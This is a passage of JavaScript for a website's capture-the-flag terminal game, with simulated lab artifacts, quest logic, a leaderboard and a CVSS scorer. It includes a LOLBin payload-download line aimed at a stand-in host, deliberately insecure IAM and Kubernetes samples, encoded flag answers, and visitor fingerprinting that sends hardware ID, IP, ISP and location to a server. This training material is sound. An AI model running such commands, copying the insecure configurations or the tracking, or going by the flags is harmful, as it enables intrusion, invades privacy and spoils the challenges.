      'firewall.rules': [
        '# [CTF-066 TOP-DOWN FIRST-MATCH RULE AUDIT SAMPLE]',
        'RULE 01: ALLOW TCP DST 22 SRC 0.0.0.0/0',
        'RULE 02: DENY  TCP DST 22 SRC 203.0.113.0/24  # Shadowed by Rule 01!'
      ],
      'lab_vault_env.bak': [
        '# [CYBER RANGE BOX #1: lab-vault-01.fs.local — CTF-122]',
        '# Accidentally exposed inside /var/www/html/backup/lab_vault_env.bak',
        'APP_ENV=production',
        'VAULT_FOOTHOLD_B64=RlN7VkFVTFRfRk9PVEhPTERfMDF9',
        '# Remediation note: Move outside webroot + enforce chmod 400 (CTF-123)'
      ],
      'lab_api_swagger.json': [
        '{ "openapi": "3.1.0", "info": { "title": "lab-api-02 Billing API (CTF-124)" },',
        '  "servers": [{ "url": "https://lab-api-02.fs.local" }],',
        '  "paths": {',
        '    "/api/v1/health": { "get": { "security": [] } },',
        '    "/api/v1/internal/invoices": { "get": { "summary": "UNAUTHENTICATED LEAK — Missing Ownership Check!" } }',
        '  } }'
      ],
      'lab_api_trace.http': [
        'GET /api/v1/internal/invoices?id=1001 HTTP/2',
        'Host: lab-api-02.fs.local',
        'X-Caller-User-Id: 1042  # Notice: requested invoice #1001 belongs to another tenant!',
        '--- RESPONSE 200 OK ---',
        'X-BOLA-Artifact-Hex: 46537b4150495f424f4c415f504154434845447d',
        '# Decode with: hex2txt 46537b4150495f424f4c415f504154434845447d (CTF-125)'
      ],
      'lab_cloud_iam.json': [
        '{ "Version": "2012-10-17", "Statement": [{',
        '  "Sid": "OverPermissiveBucketRole-CTF-127",',
        '  "Effect": "Allow",',
        '  "Action": "s3:*",',
        '  "Resource": "*"',
        '}] }'
      ],
      'lab_k8s_pod.yaml': [
        'apiVersion: v1',
        'kind: Pod',
        'metadata: { name: "lab-k8s-04-audit-pod" }',
        'spec:',
        '  containers:',
        '    - name: worker',
        '      securityContext: { privileged: true, readOnlyRootFilesystem: false }',
        '  volumes:',
        '    - name: node-root',
        '      hostPath: { path: "/" }'
      ],
      'lab_soc_edr.log': [
        '2027-01-02T06:14:02Z [EDR-SENSOR] host=lab-soc-05.fs.local severity=CRITICAL',
        'parent=w3wp.exe -> child=certutil.exe args="-urlcache -split -f https://cdn.invalid/stage.bin"',
        'exfil_dns_hex=3d 30 56 4d 54 68 55 58 6b 39 56 59 54 4e 31 53 31 46 54 57 35 6c 52',
        '# CTF-133: Identify abused LOLBin. CTF-134: hex2txt -> rev -> b64dec!'
      ]
    };

    // Original Virtual Cyber-Range Machines (100% Plagiarism-Free Hands-On Enumeration Labs!)
    const CTF_RANGE_BOXES = [
      {
        id: 'lab-vault-01', host: 'lab-vault-01.fs.local', tier: 'EASY', reqRank: 0, quests: 'CTF-121..123',
        os: 'Debian 13 Hardened Lab VM', ip: '10.10.14.11',
        ports: ['22/tcp OpenSSH 9.6p1', '80/tcp Nginx 1.26 (robots.txt leak)', '443/tcp TLS 1.3'],
        notes: [
          'HTTP GET /robots.txt -> Disallow: /backup/lab_vault_env.bak',
          'Next step: Inspect "cat lab_vault_env.bak" & decode Base64 token, then audit chmod permissions (CTF-121..123).'
        ]
      },
      {
        id: 'lab-api-02', host: 'lab-api-02.fs.local', tier: 'NORMAL', reqRank: 2, quests: 'CTF-124..126',
        os: 'Alpine Linux Node.js Microservice', ip: '10.10.14.22',
        ports: ['443/tcp HTTPS API Gateway', '8443/tcp OpenAPI Docs (/swagger.json)'],
        notes: [
          'Found public OpenAPI schema cached in sandbox: "cat lab_api_swagger.json" & "cat lab_api_trace.http"',
          'Audit BOLA/IDOR leak and enforce JWT aud claim pinning (CTF-124..126).'
        ]
      },
      {
        id: 'lab-cloud-03', host: 'lab-cloud-03.fs.local', tier: 'HARD', reqRank: 4, quests: 'CTF-127..129',
        os: 'Cloud Linux VM + Object Storage IAM', ip: '10.10.14.33',
        ports: ['443/tcp App Proxy (SSRF risk)', '169.254.169.254 Metadata Endpoint'],
        notes: [
          'Captured IAM policy: "cat lab_cloud_iam.json" (wildcard Action audit!)',
          'Harden IMDSv2 + decrypt XOR recovery keystream with "xor 0x3c ..." (CTF-127..129).'
        ]
      },
      {
        id: 'lab-k8s-04', host: 'lab-k8s-04.fs.local', tier: 'HARD', reqRank: 4, quests: 'CTF-130..132',
        os: 'Kubernetes Worker Node 1.31', ip: '10.10.14.44',
        ports: ['6443/tcp kube-apiserver', '10250/tcp kubelet-readonly (audit)'],
        notes: [
          'Pod manifest captured: "cat lab_k8s_pod.yaml"',
          'Spot privileged container escape, hostPath "/" mount, and immutable rootfs hardening (CTF-130..132).'
        ]
      },
      {
        id: 'lab-soc-05', host: 'lab-soc-05.fs.local', tier: 'ELITE', reqRank: 6, quests: 'CTF-133..135',
        os: 'Enterprise SOC Windows/Linux Telemetry Host', ip: '10.10.14.55',
        ports: ['443/tcp EDR Telemetry Channel', '5985/tcp WinRM (Isolated)'],
        notes: [
          'EDR sensor alert captured: "cat lab_soc_edr.log"',
          'Hunt LOLBin execution, unwrap Hex -> Rev -> Base64 exfil artifact & execute host isolation (CTF-133..135).'
        ]
      }
    ];

    const CTF_STATE_KEY = 'fs_ctf_100_state_v2';
    function countSolvedByTier(solvedList) {
      const counts = { easy: 0, normal: 0, hard: 0, elite: 0 };
      const set = new Set(solvedList || []);
      CTF_QUEST_CHAIN.forEach((q) => {
        if (set.has(q.id) && counts[q.tier] != null) counts[q.tier] += 1;
      });
      return counts;
    }

    function computeCtfRank(solvedListOrCount, xp) {
      const solvedCount = Array.isArray(solvedListOrCount) ? solvedListOrCount.length : Number(solvedListOrCount || 0);
      const tc = Array.isArray(solvedListOrCount)
        ? countSolvedByTier(solvedListOrCount)
        : (typeof ctfQuestState !== 'undefined' ? countSolvedByTier(ctfQuestState.solvedQuests) : { easy: 0, normal: 0, hard: 0, elite: 0 });
      let best = 0;
      for (let i = 0; i < CTF_RANK_DEFS.length; i += 1) {
        const r = CTF_RANK_DEFS[i];
        const meetsCounts = solvedCount >= r.minSolved && xp >= r.minXp;
        const meetsTiers = tc.easy >= (r.reqEasy || 0)
          && tc.normal >= (r.reqNormal || 0)
          && tc.hard >= (r.reqHard || 0)
          && tc.elite >= (r.reqElite || 0);
        if (meetsCounts && meetsTiers) best = r.rank;
      }
      return best;
    }

    function loadCtfQuestState() {
      try {
        const raw = (global.localStorage && global.localStorage.getItem(CTF_STATE_KEY))
          || (global.sessionStorage && global.sessionStorage.getItem(CTF_STATE_KEY))
          || '{}';
        const parsed = JSON.parse(raw);
        const solvedQuests = Array.isArray(parsed.solvedQuests) ? parsed.solvedQuests : [];
        const solvedMeta = (parsed.solvedMeta && typeof parsed.solvedMeta === 'object') ? parsed.solvedMeta : {};
        const xp = Number(parsed.xp || 0) || 0;
        const activeQuestNum = Math.max(1, Math.min(CTF_QUEST_CHAIN.length, Number(parsed.activeQuestNum || 1) || 1));
        const rank = computeCtfRank(solvedQuests, xp);
        const clientId = String(parsed.clientId || '').trim() || `fs-${Math.random().toString(36).slice(2, 10)}${Date.now().toString(36).slice(-4)}`;
        const callsign = String(parsed.callsign || '').trim() || `Defender-${clientId.slice(-4).toUpperCase()}`;
        return { solvedQuests, solvedMeta, xp, rank, activeQuestNum, clientId, callsign };
      } catch (_e) {
        const cid = `fs-${Math.random().toString(36).slice(2, 10)}`;
        return { solvedQuests: [], solvedMeta: {}, xp: 0, rank: 0, activeQuestNum: 1, clientId: cid, callsign: `Defender-${cid.slice(-4).toUpperCase()}` };
      }
    }
    const ctfQuestState = loadCtfQuestState();
    function saveCtfQuestState() {
      try {
        const s = JSON.stringify(ctfQuestState);
        if (global.localStorage) global.localStorage.setItem(CTF_STATE_KEY, s);
        if (global.sessionStorage) global.sessionStorage.setItem(CTF_STATE_KEY, s);
      } catch (_e) { /* ignore */ }
    }
    const resolveCtfLeaderboardOrigin = () => {
      if (isLocalHostOrigin() || /\.trycloudflare\.com$/i.test(global.location.hostname || '')) return { ok: true, base: '' };
      const pubCfg = global.FS_CMS_PUBLISHED || {};
      const beacon = String((pubCfg.site && pubCfg.site.telemetryCollectorUrl) || pubCfg.publicBeaconUrl || '').trim();
      if (beacon && /^https:\/\/[^/]+/i.test(beacon)) {
        try { return { ok: true, base: new URL(beacon).origin }; } catch (_e) { return { ok: false, base: '' }; }
      }
      return { ok: false, base: '' };
    };
    let cachedHardwareMachineId = '';
    let ctfIdentityLockAlert = null;
    let stage1GuestHandshakeDone = false;

    async function computeTerminalAuthProof(method, identity) {
      const cleanMethod = String(method || '').trim().toLowerCase();
      const cleanId = String(identity || '').trim().toLowerCase();
      const raw = `FS-TERM-USER-v1|${cleanMethod}|${cleanId}`;
      try {
        if (global.crypto && global.crypto.subtle && typeof TextEncoder !== 'undefined') {
          const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(raw));
          return Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
        }
      } catch (_e) { /* fallback */ }
      return '';
    }

    function getKnownLiveVisitorIps() {
      const out = new Set();
      const addIp = (val) => {
        const s = String(val || '').trim().replace(/^::ffff:/i, '').toLowerCase();
        if (/^(\d{1,3}\.){3}\d{1,3}$|^[0-9a-f:]{6,}$/i.test(s)) out.add(s);
      };
      if (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) addIp(ctfVisitorNet.ip);
      try {
        const holoNet = global.FS_HOLO && typeof global.FS_HOLO.getNetworkState === 'function'
          ? global.FS_HOLO.getNetworkState()
          : null;
        if (holoNet && holoNet.viewerIp) addIp(holoNet.viewerIp);
      } catch (_e) { /* ignore */ }
      if (isLocalHostOrigin()) {
        out.add('127.0.0.1');
        out.add('::1');
      }
      return [...out];
    }

    function isTerminalUserVerifiedForWof() {
      return Boolean(
        ctfQuestState.terminalUserVerified ||
        getTerminalRole() === 'user' ||
        getTerminalRole() === 'admin' ||
        Number(ctfQuestState.rank || 0) >= 3
      );
    }
    async function getOrComputeMachineId() {
      if (cachedHardwareMachineId) return cachedHardwareMachineId;
      try {
        let gpuInfo = 'gpu-std';
        try {
          const c = document.createElement('canvas');
          const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
          if (gl) {
            const dbg = gl.getExtension('WEBGL_debug_renderer_info');
            gpuInfo = dbg
              ? `${gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) || ''}|${gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || ''}`
              : String(gl.getParameter(gl.RENDERER) || 'webgl');
          }
        } catch (_e) { /* ignore */ }
        const scr = global.screen || {};
        const tz = (Intl && Intl.DateTimeFormat && Intl.DateTimeFormat().resolvedOptions().timeZone) || 'UTC';
        const hwRaw = [
          navigator.platform || '',
          navigator.hardwareConcurrency || 0,
          navigator.deviceMemory || 0,
          `${scr.width || 0}x${scr.height || 0}x${scr.colorDepth || 0}`,
          navigator.maxTouchPoints || 0,
          tz,
          gpuInfo
        ].join('||');
        if (global.crypto && global.crypto.subtle && typeof TextEncoder !== 'undefined') {
          const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(`FS-HWID-2027|${hwRaw}`));
          const hex = Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join('');
          cachedHardwareMachineId = `HW-${hex.slice(0, 16).toUpperCase()}`;
        } else {
          let h = 2166136261;
          for (let i = 0; i < hwRaw.length; i += 1) { h ^= hwRaw.charCodeAt(i); h = Math.imul(h, 16777619); }
          cachedHardwareMachineId = `HW-${(h >>> 0).toString(16).padStart(8, '0').toUpperCase()}A1B2C3D4`;
        }
      } catch (_e) {
        cachedHardwareMachineId = `HW-${String(ctfQuestState.clientId || '00000000').replace(/[^a-zA-Z0-9]/g, '').slice(0, 12).toUpperCase()}`;
      }
      return cachedHardwareMachineId;
    }

    function bindToExistingServerProfile(bp) {
      if (!bp || !bp.clientId) return;
      ctfQuestState.clientId = bp.clientId;
      if (bp.callsign) ctfQuestState.callsign = bp.callsign;
      if (Array.isArray(bp.solvedQuests)) {
        const merged = new Set([...(ctfQuestState.solvedQuests || []), ...bp.solvedQuests]);
        ctfQuestState.solvedQuests = [...merged];
      }
      recalcCtfProgress();
      saveCtfQuestState();
      ctfIdentityLockAlert = null;
    }

    async function syncCtfLeaderboardProfile(extraOpts) {
      const apiBase = resolveCtfLeaderboardOrigin();
      if (!apiBase.ok) return null;
      if (!isTerminalUserVerifiedForWof()) {
        return {
          ok: false,
          code: 'TERMINAL_USER_AUTH_REQUIRED',
          error: '🔒 TERMINAL USER ACCESS REQUIRED: Crack the TerminalDeck personal operator login inside TTY0 first to earn admission onto the Public Wall of Fame & Challengers Bulletin.'
        };
      }
      try {
        const opts = extraOpts && typeof extraOpts === 'object' ? extraOpts : {};
        const machineId = await getOrComputeMachineId();
        let authMethod = ctfQuestState.terminalAuthMethod || (getTerminalRole() === 'admin' ? 'admin' : (Number(ctfQuestState.rank || 0) >= 3 ? 'ctf-rank3' : ''));
        let authProof = ctfQuestState.terminalAuthProof || '';
        if (!authProof && authMethod === 'ip-login' && ctfQuestState.terminalAuthIdentity) {
          authProof = await computeTerminalAuthProof('ip-login', ctfQuestState.terminalAuthIdentity);
        } else if (!authProof && authMethod === 'callsign-login' && ctfQuestState.callsign) {
          authProof = await computeTerminalAuthProof('callsign-login', ctfQuestState.callsign);
        }
        const payload = {
          clientId: ctfQuestState.clientId,
          machineId,
          callsign: ctfQuestState.callsign,
          solvedQuests: ctfQuestState.solvedQuests,
          publicIp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) ? ctfVisitorNet.ip : '',
          location: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.loc) ? ctfVisitorNet.loc : 'Global Node',
          isp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp) ? ctfVisitorNet.isp : '',
          device: typeof getVisitorDeviceLabel === 'function' ? getVisitorDeviceLabel() : '',
          roleTitle: opts.roleTitle != null ? opts.roleTitle : (ctfQuestState.roleTitle || ''),
          bio: opts.bio != null ? opts.bio : (ctfQuestState.bio || ''),
          socialUrl: opts.socialUrl != null ? opts.socialUrl : (ctfQuestState.socialUrl || ''),
          submitProfile: Boolean(opts.submitProfile || opts.submitWallOfFame),
          submitWallOfFame: Boolean(opts.submitWallOfFame),
          terminalUserVerified: true,
          terminalAuthMethod: authMethod,
          terminalAuthProof: authProof
        };
        const resp = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload)
        });
        const data = await resp.json().catch(() => null);
        if (resp.ok && data && data.ok && data.entry) {
          ctfIdentityLockAlert = null;
          ctfQuestState.hwidTag = data.entry.hwidTag || machineId.slice(0, 9);
          ctfQuestState.ipLockStatus = data.entry.ipLockStatus || 'VERIFIED_1IP_HWID';
          if (data.entry.profileSubmitted) ctfQuestState.profileSubmitted = true;
          if (data.entry.wallOfFameSubmitted) ctfQuestState.wallOfFameSubmitted = true;
          saveCtfQuestState();
          if (typeof hydratePublicWallOfFame === 'function') hydratePublicWallOfFame();
          return data;
        }
        if (data && !data.ok) {
          // If this computer/IP ALREADY owns a profile and local session has 0 solves, automatically bind seamlessly to prevent duplicate profiles!
          if (data.code === 'PROFILE_ALREADY_EXISTS' && data.boundProfile && (ctfQuestState.solvedQuests || []).length === 0) {
            bindToExistingServerProfile(data.boundProfile);
            showToast(`🔒 Resumed your bound IP/Hardware profile: ${data.boundProfile.callsign}`);
            if (typeof hydratePublicWallOfFame === 'function') hydratePublicWallOfFame();
            return { ok: true, resumed: true, entry: data.boundProfile };
          }
          ctfIdentityLockAlert = {
            code: data.code || 'IDENTITY_LOCK',
            error: data.error || 'Identity / IP Lock rule rejected this update.',
            boundProfile: data.boundProfile || null
          };
          return data;
        }
        return null;
      } catch (_e) {
        return null;
      }
    }

    function isQuestUnlocked(q) {
      if (!q) return false;
      const req = Number(q.reqRank || 0);
      return ctfQuestState.rank >= req;
    }

    function getTierSolvedCounts() {
      const counts = { easy: 0, normal: 0, hard: 0, elite: 0 };
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      CTF_QUEST_CHAIN.forEach((q) => {
        if (solvedSet.has(q.id) && counts[q.tier] != null) counts[q.tier] += 1;
      });
      return counts;
    }

    function getActiveQuest() {
      const byNum = CTF_QUEST_CHAIN.find((q) => q.num === ctfQuestState.activeQuestNum);
      if (byNum && isQuestUnlocked(byNum)) return byNum;
      const firstOpen = CTF_QUEST_CHAIN.find((q) => isQuestUnlocked(q) && !ctfQuestState.solvedQuests.includes(q.id));
      return firstOpen || CTF_QUEST_CHAIN[0];
    }

    function findNextUnsolvedQuest(preferTier, afterNum = 0) {
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const pool = CTF_QUEST_CHAIN.filter((q) => isQuestUnlocked(q) && !solvedSet.has(q.id) && (!preferTier || q.tier === preferTier));
      if (!pool.length) return null;
      return pool.find((q) => q.num > afterNum) || pool[0];
    }

    function printSingleQuestBrief(q) {
      if (!q) return;
      const solved = ctfQuestState.solvedQuests.includes(q.id);
      printLine('====================================================================', 'dim');
      printLine(`[${q.id} // ${q.tierLabel} • ${q.domain} • +${q.xp} XP] ${q.title}${solved ? ' [✓ SOLVED]' : ''}`, solved ? 'ok' : 'access');
      printLine(`TASK   : ${q.prompt}`, 'sys');
      printLine(`SUBMIT : flag <answer>  •  Hint: "hint"  •  Hop: "hop <1-${CTF_QUEST_CHAIN.length}>" or "hop next"`, 'dim');
      printLine('====================================================================', 'dim');
    }

    function printQuestLadder(filterArg) {
      const raw = String(filterArg || '').trim().toLowerCase();
      const solvedSet = new Set(ctfQuestState.solvedQuests);
      const tc = getTierSolvedCounts();
      const active = getActiveQuest();

      let tierFilter = '';
      let pageNum = 1;
      if (['easy', 'normal', 'hard', 'elite'].includes(raw)) {
        tierFilter = raw;
      } else if (/^\d+$/.test(raw)) {
        pageNum = Math.max(1, Number(raw));
      } else if (raw && raw !== 'all') {
        const byDomain = CTF_QUEST_CHAIN.filter((q) => q.domain.toLowerCase().includes(raw) || q.title.toLowerCase().includes(raw));
        if (byDomain.length) {
          printLine(`=== MATCHING CTF QUESTS ("${raw}" • ${byDomain.length} found) ===`, 'ok');
          byDomain.slice(0, 15).forEach((q) => {
            const done = solvedSet.has(q.id);
            const open = isQuestUnlocked(q);
            const b = done ? '[✓]' : (!open ? `[🔒R${q.reqRank}]` : (active && active.id === q.id ? '[►]' : '[○]'));
            printLine(`  ${b} #${String(q.num).padStart(3, '0')} [${q.tierLabel.padEnd(6)}] ${q.title} (+${q.xp}XP • ${q.domain})`, done ? 'ok' : (open ? 'sys' : 'dim'));
          });
          printLine('Jump to any unlocked quest: "hop <number>" (e.g. "hop 12")', 'dim');
          return;
        }
      }

      const list = tierFilter ? CTF_QUEST_CHAIN.filter((q) => q.tier === tierFilter) : CTF_QUEST_CHAIN;
      const perPage = 10;
      const totalPages = Math.max(1, Math.ceil(list.length / perPage));
      if (!raw && !tierFilter && active) {
        pageNum = Math.min(totalPages, Math.floor((active.num - 1) / perPage) + 1);
      } else {
        pageNum = Math.min(totalPages, pageNum);
      }
      const slice = list.slice((pageNum - 1) * perPage, pageNum * perPage);

      printLine('====================================================================', 'dim');
      printLine(`[${CTF_QUEST_CHAIN.length}-QUEST CTF ARENA] ${CTF_RANKS[ctfQuestState.rank]} • ${ctfQuestState.xp}/${CTF_TOTAL_XP_POOL} XP (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} SOLVED)`, 'ok');
      printLine(`TIERS : EASY ${tc.easy}/${CTF_TIER_TOTALS.easy} (R0) | NORMAL ${tc.normal}/${CTF_TIER_TOTALS.normal} (R2) | HARD ${tc.hard}/${CTF_TIER_TOTALS.hard} (R4) | ELITE ${tc.elite}/${CTF_TIER_TOTALS.elite} (R6)`, 'sys');
      printLine(`VIEW  : ${tierFilter ? tierFilter.toUpperCase() : `ALL ${CTF_QUEST_CHAIN.length} QUESTS`} — Page ${pageNum}/${totalPages} (use "quests <1-${totalPages}>" or "quests easy|normal|hard|elite")`, 'dim');
      slice.forEach((q) => {
        const done = solvedSet.has(q.id);
        const open = isQuestUnlocked(q);
        const isCur = active && active.id === q.id;
        const badge = done ? '[✓ SOLVED]' : (!open ? `[🔒 R${q.reqRank} ]` : (isCur ? '[► ACTIVE]' : '[○ OPEN  ]'));
        printLine(`  ${badge} #${String(q.num).padStart(3, '0')} [${q.tierLabel.padEnd(6)}] ${q.title} (${q.domain} • +${q.xp}XP)`, done ? 'ok' : (isCur ? 'access' : (open ? 'sys' : 'dim')));
      });
      if (active) {
        printLine(`ACTIVE #${String(active.num).padStart(3, '0')} -> ${active.prompt}`, 'access');
      }
      printLine(`HOP ANYTIME: "hop <1-${CTF_QUEST_CHAIN.length}>" | "hop next" | "hop easy|normal|hard|elite" | "tracks" | "flag <ans>"`, 'dim');
      printLine('====================================================================', 'dim');
    }

    function tryRunCtfToolkitCommand(cmd, restArgs, cleaned) {
      if (cmd === 'quests' || cmd === 'missions') {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printQuestLadder(restArgs);
        return true;
      }
      if (cmd === 'quest' || cmd === 'hop' || cmd === 'start' || cmd === 'select' || cmd === 'next') {
        playHudSfx('tty-exec');
        const targetArg = cmd === 'next' ? 'next' : String(restArgs || '').trim().toLowerCase();
        if (!targetArg) {
          printSingleQuestBrief(getActiveQuest());
          return true;
        }
        let targetQ = null;
        if (targetArg === 'next' || targetArg === 'random') {
          const cur = getActiveQuest();
          targetQ = findNextUnsolvedQuest('', cur ? cur.num : 0);
          if (!targetQ) {
            printLine(`[ALL UNLOCKED CLEARED] Every unlocked quest is solved! Check "rank" to see your next tier or celebrate ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length}!`, 'ok');
            return true;
          }
        } else if (['easy', 'normal', 'hard', 'elite'].includes(targetArg)) {
          const tierReq = CTF_TIER_META[targetArg]?.reqRank || 0;
          if (ctfQuestState.rank < tierReq) {
            const reqDef = CTF_RANK_DEFS[tierReq];
            playHudSfx('tty-deny');
            printLine(`[TIER SEALED] ${targetArg.toUpperCase()} Tier unlocks at ${reqDef ? reqDef.title : `RANK ${tierReq}`} (${reqDef ? `${reqDef.minSolved} solved & ${reqDef.minXp} XP` : ''}). Current: ${ctfQuestState.solvedQuests.length} solved, ${ctfQuestState.xp} XP.`, 'warn');
            return true;
          }
          targetQ = findNextUnsolvedQuest(targetArg, 0) || CTF_QUEST_CHAIN.find((q) => q.tier === targetArg);
        } else {
          const mNum = targetArg.match(/^(?:ctf-)?0*(\d{1,3})$/);
          if (mNum) {
            const n = Number(mNum[1]);
            targetQ = CTF_QUEST_CHAIN.find((q) => q.num === n) || null;
          }
        }
        if (!targetQ) {
          playHudSfx('tty-deny');
          printLine(`[USAGE] hop <1-${CTF_QUEST_CHAIN.length}> | hop CTF-026 | hop next | hop easy|normal|hard|elite`, 'warn');
          return true;
        }
        if (!isQuestUnlocked(targetQ)) {
          const reqDef = CTF_RANK_DEFS[targetQ.reqRank];
          playHudSfx('tty-deny');
          printLine(`[QUEST SEALED // ${targetQ.id}] ${targetQ.tierLabel} Tier requires ${reqDef ? reqDef.title : `RANK ${targetQ.reqRank}`} (${reqDef ? `${reqDef.minSolved} solved & ${reqDef.minXp} XP` : ''}). Solve more unlocked quests first ("hop next")!`, 'warn');
          return true;
        }
        ctfQuestState.activeQuestNum = targetQ.num;
        saveCtfQuestState();
        reportTerminalProbe(cleaned, 'CHALLENGE_VIEWED');
        printSingleQuestBrief(targetQ);
        if (typeof refreshCtfQuestHudPanel === 'function') refreshCtfQuestHudPanel();
        return true;
      }
      if (cmd === 'tracks' || cmd === 'domains') {
        playHudSfx('tty-exec');
        const solvedSet = new Set(ctfQuestState.solvedQuests);
        const byDom = new Map();
        CTF_QUEST_CHAIN.forEach((q) => {
          const entry = byDom.get(q.domain) || { total: 0, done: 0 };
          entry.total += 1;
          if (solvedSet.has(q.id)) entry.done += 1;
          byDom.set(q.domain, entry);
        });
        printLine(`CYBERSECURITY CAREER TRACKS (${CTF_QUEST_CHAIN.length} REAL-WORLD CHALLENGES):`, 'ok');
        byDom.forEach((v, dom) => {
          printLine(`  ${dom.padEnd(28)} ${String(v.done).padStart(2)}/${String(v.total).padEnd(2)} solved   (filter: quests ${dom.split(' ')[0].toLowerCase()})`, v.done === v.total ? 'ok' : 'sys');
        });
        return true;
      }
      if (cmd === 'boxes' || cmd === 'machines' || cmd === 'labs' || cmd === 'range') {
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        printLine('====================================================================', 'dim');
        printLine('FS-OS CYBER RANGE // 5 ORIGINAL VIRTUAL LAB MACHINES (100% SANDBOXED)', 'ok');
        CTF_RANGE_BOXES.forEach((b, i) => {
          const open = ctfQuestState.rank >= b.reqRank;
          printLine(`  [${open ? 'ONLINE' : `🔒 R${b.reqRank} `}] #${i + 1} ${b.id.padEnd(14)} (${b.ip}) • ${b.tier.padEnd(6)} • ${b.quests} — ${b.os}`, open ? 'sys' : 'dim');
        });
        printLine('EXPLORE: Run "scan lab-vault-01" (or any unlocked box) to enumerate services & clues!', 'access');
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'scan' || cmd === 'enum' || cmd === 'recon-box') {
        const targetRaw = String(restArgs || '').trim().toLowerCase().replace(/\.fs\.local$/, '');
        if (!targetRaw) {
          printLine('[USAGE] scan <lab-vault-01 | lab-api-02 | lab-cloud-03 | lab-k8s-04 | lab-soc-05> (run "boxes" to list all)', 'warn');
          return true;
        }
        const box = CTF_RANGE_BOXES.find((b) => b.id === targetRaw || b.ip === targetRaw || b.host === targetRaw);
        if (!box) {
          playHudSfx('tty-deny');
          printLine(`[SANDBOX SCANNER] Unknown virtual target "${targetRaw}". Available Cyber-Range boxes: ${CTF_RANGE_BOXES.map((b) => b.id).join(', ')}`, 'warn');
          return true;
        }
        if (ctfQuestState.rank < box.reqRank) {
          playHudSfx('tty-deny');
          printLine(`[BOX SEALED // ${box.id}] Requires Rank ${box.reqRank}+ (Current: Rank ${ctfQuestState.rank}). Clear earlier tier tasks first!`, 'warn');
          return true;
        }
        playHudSfx('tty-exec');
        reportTerminalProbe(cleaned, 'CTF_SANDBOX_RECON');
        printLine(`=== [VIRTUAL PORT & SERVICE ENUMERATION // ${box.host} (${box.ip})] ===`, 'ok');
        printLine(`OS FINGERPRINT : ${box.os} • Quest Track: ${box.quests}`, 'sys');
        box.ports.forEach((p) => printLine(`  OPEN  ${p}`, 'ok'));
        box.notes.forEach((n) => printLine(`  FINDING -> ${n}`, 'access'));
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'bounties' || cmd === 'bounty' || cmd === 'triage') {
        playHudSfx('tty-exec');
        const solvedSet = new Set(ctfQuestState.solvedQuests);
        const list = CTF_QUEST_CHAIN.filter((q) => q.num >= 136);
        printLine('====================================================================', 'dim');
        printLine('FS-OS BUG-BOUNTY TRIAGE PROGRAM // 15 ORIGINAL DISCLOSURE CASES (CTF-136..150)', 'ok');
        list.forEach((q) => {
          const done = solvedSet.has(q.id);
          const open = isQuestUnlocked(q);
          const tag = done ? '[✓ TRIAGED]' : (open ? '[○ OPEN   ]' : `[🔒 R${q.reqRank}    ]`);
          printLine(`  ${tag} #${q.num} [${q.tierLabel.padEnd(6)}] ${q.title} (+${q.xp} XP)`, done ? 'ok' : (open ? 'sys' : 'dim'));
        });
        printLine('TIP: Run "hop 136" to start Bounty Triage, or "cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" to score CVSS v3.1!', 'dim');
        printLine('====================================================================', 'dim');
        return true;
      }
      if (cmd === 'cvss') {
        const vec = String(restArgs || '').trim().toUpperCase().replace(/^CVSS:3\.[01]\//, '');
        if (!vec || !vec.includes('AV:')) {
          printLine('[USAGE] cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  (Calculates exact CVSS v3.1 Base Score)', 'warn');
          return true;
        }
        const kv = {};
        vec.split('/').forEach((seg) => {
          const [k, v] = seg.split(':');
          if (k && v) kv[k] = v;
        });
        const AV = { N: 0.85, A: 0.62, L: 0.55, P: 0.2 }[kv.AV];
        const AC = { L: 0.77, H: 0.44 }[kv.AC];
        const scChanged = kv.S === 'C';
        const PR = (scChanged ? { N: 0.85, L: 0.68, H: 0.5 } : { N: 0.85, L: 0.62, H: 0.27 })[kv.PR];
        const UI = { N: 0.85, R: 0.62 }[kv.UI];
        const C = { H: 0.56, L: 0.22, N: 0 }[kv.C];
        const I = { H: 0.56, L: 0.22, N: 0 }[kv.I];
        const A = { H: 0.56, L: 0.22, N: 0 }[kv.A];
        if ([AV, AC, PR, UI, C, I, A].some((x) => x === undefined) || (kv.S !== 'U' && kv.S !== 'C')) {
          printLine('[CVSS v3.1] Missing or invalid metric. Required: AV, AC, PR, UI, S (U/C), C, I, A.', 'warn');
          return true;
        }
        const iss = 1 - ((1 - C) * (1 - I) * (1 - A));
        const impact = scChanged
          ? 7.52 * (iss - 0.029) - 3.25 * Math.pow(iss - 0.02, 15)
          : 6.42 * iss;
        const exploitability = 8.22 * AV * AC * PR * UI;
        let base = 0;
        if (impact > 0) {
          const rawScore = scChanged ? Math.min(1.08 * (impact + exploitability), 10) : Math.min(impact + exploitability, 10);
          base = Math.ceil(rawScore * 10 - 1e-9) / 10;
        }
        const sev = base >= 9.0 ? 'CRITICAL' : (base >= 7.0 ? 'HIGH' : (base >= 4.0 ? 'MEDIUM' : (base > 0 ? 'LOW' : 'NONE')));
        playHudSfx('tty-exec');
        printLine(`[CVSS v3.1] Vector: CVSS:3.1/${vec}`, 'sys');
